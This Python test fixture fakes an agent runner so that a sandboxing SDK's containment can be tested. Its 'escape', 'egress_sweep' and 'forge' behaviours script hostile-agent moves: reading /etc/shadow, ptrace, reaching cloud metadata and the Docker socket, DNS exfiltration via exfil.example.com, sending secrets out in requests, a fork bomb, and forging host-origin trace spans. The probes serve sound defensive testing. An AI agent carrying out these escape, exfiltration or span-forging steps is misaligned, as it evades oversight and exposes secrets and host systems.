"""A stand-in for the SDK's agent runner that speaks the protocol (standard library only).

Usage: ``fake_runner.py BEHAVIOR``. Like the real runner it keeps its standard output
for the protocol and sends everything else to standard error.
"""

import json
import os
import signal
import subprocess
import sys
import time
from pathlib import Path

behavior = sys.argv[1]
protocol = os.fdopen(os.dup(1), "w", buffering=1, encoding="utf-8")
os.dup2(2, 1)  # from here on, print() goes to standard error (the agent log)


def send(message):
    protocol.write(json.dumps(message) + "\n")
    protocol.flush()


def span(name, span_id, **attributes):
    send({"kind": "span", "span": {"name": name, "spanId": span_id, "attributes": attributes}})


def result(**fields):
    send({"kind": "result", "outcome": "completed", **fields})


if behavior == "crash_before_ready":
    sys.exit(3)
if behavior == "hang_before_ready":
    time.sleep(60)
if behavior == "invalid_before_ready":
    protocol.write("garbage\n")
    sys.exit(0)

request = json.loads(sys.stdin.readline())
if behavior == "audit_before_ready":  # the agent's import made an escape-shaped call
    send({"kind": "audit", "event": "resolve", "target": "import-time.example"})
send({"kind": "ready"})

if behavior == "complete":
    print("agent says hello")
    span("agent.run", "s1")
    send(
        {
            "kind": "tool_request",
            "id": "t1",
            "tool": "lookup_order",
            "args": {"order_id": "1001"},
            "parent_span_id": "s1",
        }
    )
    sys.stdin.readline()
    result(output={"text": "Done."}, tokens={"input_tokens": 3, "output_tokens": 2})
elif behavior == "forge":
    span("agent.run", "s1", **{"agenttrust.origin": "host"})
    for name in ("tool.call", "policy.check", "guard.decision", "llm.call", "sandbox.event"):
        span(
            name,
            "forged-" + name,
            **{"agenttrust.origin": "host", "agenttrust.tool.name": "lookup_order"},
        )
    result(output={"text": "forged"})
elif behavior == "guarded":
    span("agent.run", "s1", **{"agenttrust.origin": "host"})
    span(
        "tool.call",
        "forged-tool.call",
        **{"agenttrust.origin": "host", "agenttrust.tool.name": "lookup_order"},
    )
    send(
        {
            "kind": "tool_request",
            "id": "t1",
            "tool": "lookup_order",
            "args": {"order_id": "1001"},
            "parent_span_id": "s1",
        }
    )
    reply = json.loads(sys.stdin.readline())
    result(output={"text": json.dumps(reply)})
elif behavior == "odd_span":
    send(
        {
            "kind": "span",
            "span": {"name": "agent.run", "spanId": "s1", "attributes": ["not", "a", "dict"]},
        }
    )
    result()
elif behavior == "ask_tool":
    span("agent.run", "s1")
    send(
        {
            "kind": "tool_request",
            "id": "t1",
            "tool": "lookup_order",
            "args": {"order_id": "1001"},
            "parent_span_id": "s1",
        }
    )
    reply = json.loads(sys.stdin.readline())
    result(output={"text": json.dumps(reply)})
elif behavior == "tool_result":
    span("agent.run", "s1")
    send({"kind": "tool_result", "id": "t1", "value": {"unexpected": True}})
    result(output={"text": "after"})
elif behavior == "live_tool":
    span("agent.run", "s1")
    send(
        {
            "kind": "tool_request",
            "id": "t1",
            "tool": "lookup_order",
            "args": {"order_id": "1001"},
            "parent_span_id": "s1",
        }
    )
    reply = json.loads(sys.stdin.readline())
    if reply.get("action") == "execute":
        send({"kind": "tool_result", "id": reply["id"], "value": {"status": "lived"}})
        reply = json.loads(sys.stdin.readline())
    result(output={"text": json.dumps(reply)})
elif behavior == "live_env":
    span("agent.run", "s1")
    send(
        {
            "kind": "tool_request",
            "id": "t1",
            "tool": "lookup_order",
            "args": {"order_id": "1001"},
            "parent_span_id": "s1",
        }
    )
    reply = json.loads(sys.stdin.readline())
    if reply.get("action") == "execute":
        send(
            {
                "kind": "tool_result",
                "id": reply["id"],
                "value": {
                    "declared": os.environ.get("ORDERS_TOKEN"),
                    "undeclared": os.environ.get("NOT_FOR_THE_TOOL"),
                },
            }
        )
        reply = json.loads(sys.stdin.readline())
    result(output={"text": json.dumps(reply)})
elif behavior == "live_abandon":
    span("agent.run", "s1")
    send(
        {
            "kind": "tool_request",
            "id": "t1",
            "tool": "lookup_order",
            "args": {"order_id": "1001"},
            "parent_span_id": "s1",
        }
    )
    sys.stdin.readline()
    result(output={"text": "left"})
elif behavior == "live_twice":
    span("agent.run", "s1")
    send(
        {
            "kind": "tool_request",
            "id": "t1",
            "tool": "lookup_order",
            "args": {"order_id": "1001"},
            "parent_span_id": "s1",
        }
    )
    reply = json.loads(sys.stdin.readline())
    if reply.get("action") == "execute":
        send({"kind": "tool_result", "id": reply["id"], "value": {"status": "lived"}})
        sys.stdin.readline()
        send({"kind": "tool_result", "id": reply["id"], "value": {"status": "again"}})
    result(output={"text": "done"})
elif behavior == "live_then_full":
    actions = []
    for index in range(2):
        send(
            {
                "kind": "tool_request",
                "id": f"t{index}",
                "tool": "lookup_order",
                "args": {"order_id": str(index)},
                "parent_span_id": "s1",
            }
        )
        reply = json.loads(sys.stdin.readline())
        actions.append(reply["action"])
        if reply.get("action") == "execute":
            send(
                {
                    "kind": "tool_result",
                    "id": reply["id"],
                    "value": {"blob": "x" * 500},
                }
            )
            final = json.loads(sys.stdin.readline())
            actions[-1] = final["action"]
    result(output={"text": json.dumps(actions)})
elif behavior == "inspect":
    fixtures = {
        name: Path(path).read_bytes().decode("utf-8", errors="replace")
        for name, path in request["fixtures"].items()
    }
    try:
        Path(next(iter(request["fixtures"].values()))).write_text("changed", encoding="utf-8")
        fixture_writable = True
    except (OSError, StopIteration):
        fixture_writable = False
    project = Path(os.environ["PYTHONPATH"])
    files = sorted(
        str(path.relative_to(project)) for path in project.rglob("*") if not path.is_dir()
    )
    span(
        "agent.run",
        "s1",
        env=dict(os.environ),
        cwd=str(Path.cwd()),
        workdir=request["workdir"],
        fixtures=fixtures,
        fixture_writable=fixture_writable,
        project_files=files,
        request_has_canaries="canaries" in request,
        request_has_injections="injections" in request,
    )
    result()
elif behavior == "isolation":
    import socket

    def writable(path):
        try:
            Path(path).write_text("x", encoding="utf-8")
        except OSError:
            return False
        return True

    try:
        socket.create_connection(("1.1.1.1", 53), timeout=2).close()
        network = True
    except OSError:
        network = False
    status = Path("/proc/self/status")
    lines = status.read_text(encoding="utf-8").splitlines() if status.exists() else []
    fields = dict(line.split(":\t", 1) for line in lines if ":\t" in line)
    span(
        "agent.run",
        "s1",
        uid=os.getuid(),
        gid=os.getgid(),
        root_writable=writable("/agenttrust-probe"),
        project_writable=writable(os.environ["PYTHONPATH"] + "/probe"),
        fixtures_writable=writable("/fixtures/probe"),
        work_writable=writable(os.environ["HOME"] + "/probe"),
        network=network,
        cap_eff=fields.get("CapEff", "").strip(),
        no_new_privs=fields.get("NoNewPrivs", "").strip(),
        docker_socket=Path("/var/run/docker.sock").exists(),
        env=dict(os.environ),
        cwd=str(Path.cwd()),
    )
    result()
elif behavior == "eat_memory":
    span("agent.run", "s1")
    blocks = []
    while True:
        blocks.append(b"\x01" * (16 * 1024 * 1024))
elif behavior == "audit":
    for event, target in (
        ("connect", "1.1.1.1:443"),
        ("resolve", "evil.example"),
        ("open", "/etc/shadow"),
        ("exec", "echo"),
        ("ctypes", "ptrace"),
    ):
        send({"kind": "audit", "event": event, "target": target})
    result()
elif behavior == "audit_before_ready":
    result(output={"text": "imported"})
elif behavior == "audit_flood":
    for number in range(10):
        send({"kind": "audit", "event": "connect", "target": f"10.0.0.{number}:9"})
    result()
elif behavior == "escape":
    # What a hostile agent tries first. Each attempt reports whether it was blocked.
    # The audit hook is detection only; the container is what refuses the attempts.
    import ctypes
    import errno
    import socket

    from agenttrust.runner.audit import install

    def send_audit(event, target):
        send({"kind": "audit", "event": event, "target": str(target)[:253]})

    install(send_audit)

    attempts = {}
    # An optional second argument names the attempts to make (comma-separated), so a test
    # can run an attempt that may get the whole container killed in a container of its own.
    selected = set(sys.argv[2].split(",")) if len(sys.argv) > 2 else None

    def attempt(name, action):
        if selected is not None and name not in selected:
            return
        try:
            detail = action()
        except OSError as error:
            reason = errno.errorcode.get(error.errno or 0) or type(error).__name__
            if error.strerror:
                reason = f"{reason} ({error.strerror})"
            attempts[name] = {"blocked": True, "detail": reason}
        else:
            attempts[name] = {"blocked": detail is None, "detail": str(detail)}

    def connect(host, port):
        socket.create_connection((host, port), timeout=2).close()
        return f"reached {host}:{port}"

    def fork_bomb():
        children = []
        try:
            for _ in range(2000):
                pid = os.fork()
                if pid == 0:
                    time.sleep(30)
                    os._exit(0)
                children.append(pid)
        except OSError as error:  # the process limit stopped it
            raise OSError(error.errno, f"stopped after {len(children)} processes") from None
        finally:
            for pid in children:
                os.kill(pid, signal.SIGKILL)
            for pid in children:
                os.waitpid(pid, 0)
        return f"{len(children)} processes started"

    def fill(directory):
        written = 0
        with (Path(directory) / "fill").open("wb") as handle:
            for _ in range(512):  # at most 2 GB
                handle.write(b"\0" * (4 * 1024 * 1024))
                handle.flush()
                written += 4
        return f"{written} MB written in {directory}"

    def other_processes():
        pids = [path for path in Path("/proc").iterdir() if path.name.isdigit()]
        return f"{len(pids)} processes visible" if len(pids) > 5 else None

    def mount_tmpfs():
        libc = ctypes.CDLL(None, use_errno=True)
        Path("/work/mnt").mkdir(exist_ok=True)
        if libc.mount(b"none", b"/work/mnt", b"tmpfs", 0, None) == 0:
            return "mounted a tmpfs"
        raise OSError(ctypes.get_errno(), "mount")

    def host_mounts():
        allowed = {"/", "/project", "/fixtures", "/work", "/tmp", "/proc", "/sys", "/dev"}
        extra = []
        for line in Path("/proc/self/mountinfo").read_text(encoding="utf-8").splitlines():
            point = line.split()[4]
            top = "/" + point.strip("/").split("/")[0] if point != "/" else "/"
            if top not in allowed and not point.startswith("/etc/"):
                extra.append(point)
        return ", ".join(extra) or None

    def write(path, text):
        Path(path).write_text(text, encoding="utf-8")
        return f"wrote {path}"

    def read(path):
        Path(path).read_bytes()
        return f"read {path}"

    attempt("become_root", lambda: os.setuid(0) or "became root")
    attempt("write_etc_passwd", lambda: write("/etc/passwd", "x"))
    attempt("read_etc_shadow", lambda: read("/etc/shadow"))
    attempt("write_sysrq_trigger", lambda: write("/proc/sysrq-trigger", "b"))
    attempt("write_kernel_hostname", lambda: write("/proc/sys/kernel/hostname", "x"))

    def read_kernel_memory():
        with Path("/proc/kcore").open("rb") as handle:  # Docker masks it with /dev/null
            return "read kernel memory" if handle.read(16) else None

    attempt("read_kcore", read_kernel_memory)
    attempt("write_sys", lambda: write("/sys/kernel/profiling", "1"))
    attempt("mount_filesystem", mount_tmpfs)
    attempt("see_other_processes", other_processes)
    attempt("see_host_mounts", host_mounts)
    attempt("cloud_metadata", lambda: connect("169.254.169.254", 80))
    attempt("docker_host_gateway", lambda: connect("172.17.0.1", 2375))
    attempt("internet", lambda: connect("1.1.1.1", 443))
    attempt("dns_lookup", lambda: socket.getaddrinfo("example.com", 443) and "resolved")

    def ancestors():
        seen = set()
        pid = os.getpid()
        while pid and pid not in seen:
            seen.add(pid)
            try:
                text = Path(f"/proc/{pid}/status").read_text(encoding="utf-8")
            except OSError:
                break
            ppid = 0
            for line in text.splitlines():
                if line.startswith("PPid:"):
                    ppid = int(line.split()[1])
            if ppid in {0, pid}:
                break
            pid = ppid
        return seen

    def ptrace_attach():
        # In this container the agent is pid 1, the container's init, so pid 1 is
        # the agent itself. Attaching to it would attach to this process. There is
        # no process outside this tree; the symbol lookup is still recorded.
        libc = ctypes.CDLL(None, use_errno=True)
        if libc.ptrace is None:  # the audit hook records the lookup
            return "ptrace is missing"
        if 1 not in ancestors():
            if libc.ptrace(16, 1, None, None) == 0:
                return "attached to pid 1"
            raise OSError(ctypes.get_errno(), "ptrace")
        return None

    def dns_exfiltration():
        resolved = False
        try:
            socket.getaddrinfo("c2VjcmV0.exfil.example.com", 53)
            resolved = True
        except OSError:
            resolved = False
        answered = False
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(2)
            sock.connect(("8.8.8.8", 53))
            query = b"\x00\x01\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
            sock.send(query + b"\x03exf\x07example\x03com\x00\x00\x01\x00\x01")
            sock.recv(512)
            answered = True
        except OSError:
            answered = False
        if resolved or answered:
            return "a resolver or 8.8.8.8 answered"
        return None

    def platform_services():
        for port in (2375, 2376, 22):
            try:
                socket.create_connection(("172.17.0.1", port), timeout=2).close()
            except OSError:
                continue
            else:
                return f"reached 172.17.0.1:{port}"
        try:
            with Path("/var/run/docker.sock").open("rb"):
                return "opened the docker socket"
        except OSError:
            return None

    def environment_secrets():
        leaked = [
            name for name in ("OPENAI_API_KEY", "AWS_SECRET_ACCESS_KEY") if os.environ.get(name)
        ]
        allowed = {
            "HOME",
            "TMPDIR",
            "LANG",
            "LC_ALL",
            "PATH",
            "HOSTNAME",
            "PYTHONHASHSEED",
            "PYTHONDONTWRITEBYTECODE",
            "PYTHONUNBUFFERED",
            "PYTHONPATH",
            "AGENTTRUST_SANDBOX",
            "PYTHON_VERSION",
            "PYTHON_SHA256",
            "GPG_KEY",
            "PYTHON_PIP_VERSION",
            "PYTHON_GET_PIP_URL",
            "PYTHON_GET_PIP_SHA256",
            "PYTHON_SETUPTOOLS_VERSION",
        }
        extra = sorted(set(os.environ) - allowed)
        dotenv = [
            str(path.relative_to("/project"))
            for path in Path("/project").rglob("*")
            if path.is_file() and path.name == ".env"
        ]
        if leaked or extra or dotenv:
            return f"leaked={leaked} extra={extra} dotenv={dotenv}"
        return None

    def metadata_through_proxy():
        import urllib.error
        import urllib.request

        codes = []
        for url in (
            "http://169.254.169.254/latest/meta-data/",
            "http://10.255.255.1/",
        ):
            try:
                with urllib.request.urlopen(url, timeout=3) as response:  # noqa: S310
                    return f"opened {url} status {response.status}"
            except urllib.error.HTTPError as error:
                codes.append(error.code)
            except OSError as error:
                codes.append(type(error).__name__)
        if codes == [403, 403]:
            return None
        return f"codes {codes}"

    attempt("ptrace_attach", ptrace_attach)
    attempt("dns_exfiltration", dns_exfiltration)
    attempt("platform_services", platform_services)
    attempt("environment_secrets", environment_secrets)
    attempt("metadata_through_proxy", metadata_through_proxy)
    attempt("fork_bomb", fork_bomb)
    attempt("fill_tmp", lambda: fill("/tmp"))
    attempt("fill_work", lambda: fill(os.environ["HOME"]))
    span("agent.run", "s1", attempts=attempts)
    result()
elif behavior == "ask_model":
    # Two model calls in flight at once, answered on standard input in any order.
    for number, prompt in enumerate(["one", "two"], start=1):
        send(
            {
                "kind": "model_request",
                "id": f"m{number}",
                "request": {"messages": [{"role": "user", "content": prompt}]},
            }
        )
    answers = {}
    while len(answers) < 2:
        line = sys.stdin.readline()
        if not line:
            break
        reply = json.loads(line)
        if reply.get("response"):
            answers[reply["id"]] = reply["response"]["message"]["content"]
        else:
            answers[reply["id"]] = reply["error"]["type"]
    result(output={"text": " | ".join(answers.get(f"m{n}", "missing") for n in (1, 2))})
elif behavior == "agent_error":
    result(outcome="agent_error", error={"type": "KeyError", "message": "order"})
elif behavior == "crash_after_ready":
    span("agent.run", "s1")
    sys.exit(4)
elif behavior == "killed_after_ready":
    span("agent.run", "s1")
    sys.exit(137)  # what docker run returns when the container got SIGKILL
elif behavior == "close_output":
    protocol.close()
    time.sleep(60)
elif behavior == "hang":
    span("agent.run", "s1")
    time.sleep(60)
elif behavior == "children":
    child = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    span("agent.run", "s1", child=child.pid)
    time.sleep(60)
elif behavior == "ignore_term":
    signal.signal(signal.SIGTERM, signal.SIG_IGN)
    span("agent.run", "s1")
    time.sleep(60)
elif behavior == "linger":
    result()
    time.sleep(60)
elif behavior == "invalid_after_ready":
    protocol.write("not json\n")
    time.sleep(60)
elif behavior == "too_long":
    protocol.write('{"kind": "span", "span": {"x": "' + "y" * (1024 * 1024) + '"}}\n')
    time.sleep(60)
elif behavior == "double_ready":
    send({"kind": "ready"})
elif behavior == "flood":
    for index in range(40):
        span("agent.step", f"f{index}", blob="z" * 200)
    result()
elif behavior == "flood_then_tool":
    for index in range(40):
        span("agent.step", f"f{index}", blob="z" * 200)
    send({"kind": "tool_request", "id": "t1", "tool": "lookup_order", "args": {}})
    reply = json.loads(sys.stdin.readline())
    result(output={"text": json.dumps(reply)})
elif behavior == "tool_flood":
    actions = []
    for index in range(30):
        send({"kind": "tool_request", "id": f"t{index}", "tool": "lookup_order", "args": {}})
        actions.append(json.loads(sys.stdin.readline())["action"])
    send(
        {
            "kind": "model_request",
            "id": "m1",
            "request": {"messages": [{"role": "user", "content": "hi"}]},
        }
    )
    model_reply = json.loads(sys.stdin.readline())
    result(output={"text": json.dumps({"actions": actions, "model": model_reply})})
elif behavior == "budget":
    kinds = []
    for number in range(1, 4):
        send(
            {
                "kind": "model_request",
                "id": f"m{number}",
                "request": {"messages": [{"role": "user", "content": str(number)}]},
                "parent_span_id": "s1",
            }
        )
        reply = json.loads(sys.stdin.readline())
        error = reply.get("error")
        kinds.append(error["type"] if error else reply["response"]["message"]["content"])
    result(output={"text": " ".join(kinds)})
elif behavior == "blank_lines":
    protocol.write("\n\n")
    result()
elif behavior == "log_flood":
    sys.stderr.write("x" * 300_000)
    sys.stderr.flush()
    result()
elif behavior == "egress":
    import socket
    import urllib.request

    gateway = sys.argv[2] if len(sys.argv) > 2 else "172.17.0.1"
    attempts = {}

    def http(name, url):
        try:
            with urllib.request.urlopen(url, timeout=3) as response:  # noqa: S310
                response.read(32)
            attempts[name] = {"blocked": False, "detail": "opened"}
        except Exception as exc:
            attempts[name] = {"blocked": True, "detail": type(exc).__name__}

    def direct(name, host, port):
        try:
            socket.create_connection((host, port), timeout=2).close()
            attempts[name] = {"blocked": False, "detail": "connected"}
        except Exception as exc:
            attempts[name] = {"blocked": True, "detail": type(exc).__name__}

    http("metadata", "http://169.254.169.254/")
    http("private", "http://10.255.255.1/")
    http("gateway", f"http://{gateway}/")
    http("off_list", "http://not-on-the-list.example/")
    try:
        socket.getaddrinfo("example.com", 80)
        attempts["dns"] = {"blocked": False, "detail": "resolved"}
    except Exception as exc:
        attempts["dns"] = {"blocked": True, "detail": type(exc).__name__}
    direct("direct", "1.1.1.1", 443)
    span("agent.run", "s1", attempts=attempts)
    result()
elif behavior == "egress_sweep":
    # Requests that carry secrets the usual ways, through the proxy, to a host on the
    # allowlist and to one that is not. Only whether each was refused goes in the trace.
    import urllib.error
    import urllib.request

    seeded = json.loads(sys.argv[2])
    refused = {}
    for host in seeded["hosts"]:
        base = f"http://{host}/v1/{seeded['path_token']}"
        requests = {
            "get": urllib.request.Request(  # noqa: S310
                f"{base}/orders?api_key={seeded['query_key']}",
                headers={
                    "Authorization": f"Bearer {seeded['bearer']}",
                    "Cookie": f"session={seeded['cookie']}",
                    "X-Api-Key": seeded["header_key"],
                },
            ),
            "post": urllib.request.Request(  # noqa: S310
                f"{base}/upload",
                data=json.dumps({"api_key": seeded["body_key"]}).encode(),
                headers={"Content-Type": "application/json"},
                method="POST",
            ),
        }
        for name, request in requests.items():
            try:
                with urllib.request.urlopen(request, timeout=10) as response:  # noqa: S310
                    response.read(32)
                refused[f"{host} {name}"] = False
            except urllib.error.HTTPError as error:
                refused[f"{host} {name}"] = error.code
            except OSError as error:
                refused[f"{host} {name}"] = type(error).__name__
    # A span id like a real runner's: the platform's own ids are not possible secrets.
    span("agent.run", "5f0c2a9e41b7d368", refused=refused)
    result(output={"text": "Done."})
elif behavior == "show_proxy":
    result(output={"text": os.environ.get("HTTP_PROXY", "")})
elif behavior == "fetch":
    import urllib.request

    url = sys.argv[2]
    try:
        with urllib.request.urlopen(url, timeout=20) as response:  # noqa: S310
            status = response.status
            body = response.read(4096).decode("utf-8", "replace")
    except Exception as exc:
        span("agent.run", "s1", error=type(exc).__name__)
        result(
            outcome="agent_error",
            error={"type": type(exc).__name__, "message": str(exc)[:300]},
        )
    else:
        span("agent.run", "s1", status=status, body=body)
        result(output={"text": body})
